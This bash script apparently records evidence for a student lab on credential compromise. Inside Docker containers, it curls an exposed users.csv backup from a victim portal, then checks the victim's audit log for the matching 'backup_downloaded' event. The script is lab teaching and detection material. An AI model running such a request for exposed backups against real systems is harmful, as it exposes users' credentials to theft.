#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — B1 CREDENTIAL COMPROMISE'
echo 'Run: EVID-20261202 | attacker 172.26.0.3'
echo
C 'curl http://172.26.0.2:8000/backup/users.csv'
docker exec web-attk-identity-session-hijacking.attacker.student curl -s -o /dev/null -w 'HTTP %{http_code}\n' http://172.26.0.2:8000/backup/users.csv
echo
S '[AUDIT LOG]'
C 'jq select backup_downloaded'
docker exec web-attk-identity-session-hijacking.victim-portal.student jq -r 'select(.event_type=="backup_downloaded") | "\(.event_type) src=\(.src_ip) result=\(.result)"' /var/log/datn/app.jsonl | tail -1
echo
echo 'Expected: HTTP 200; backup_downloaded from .3'
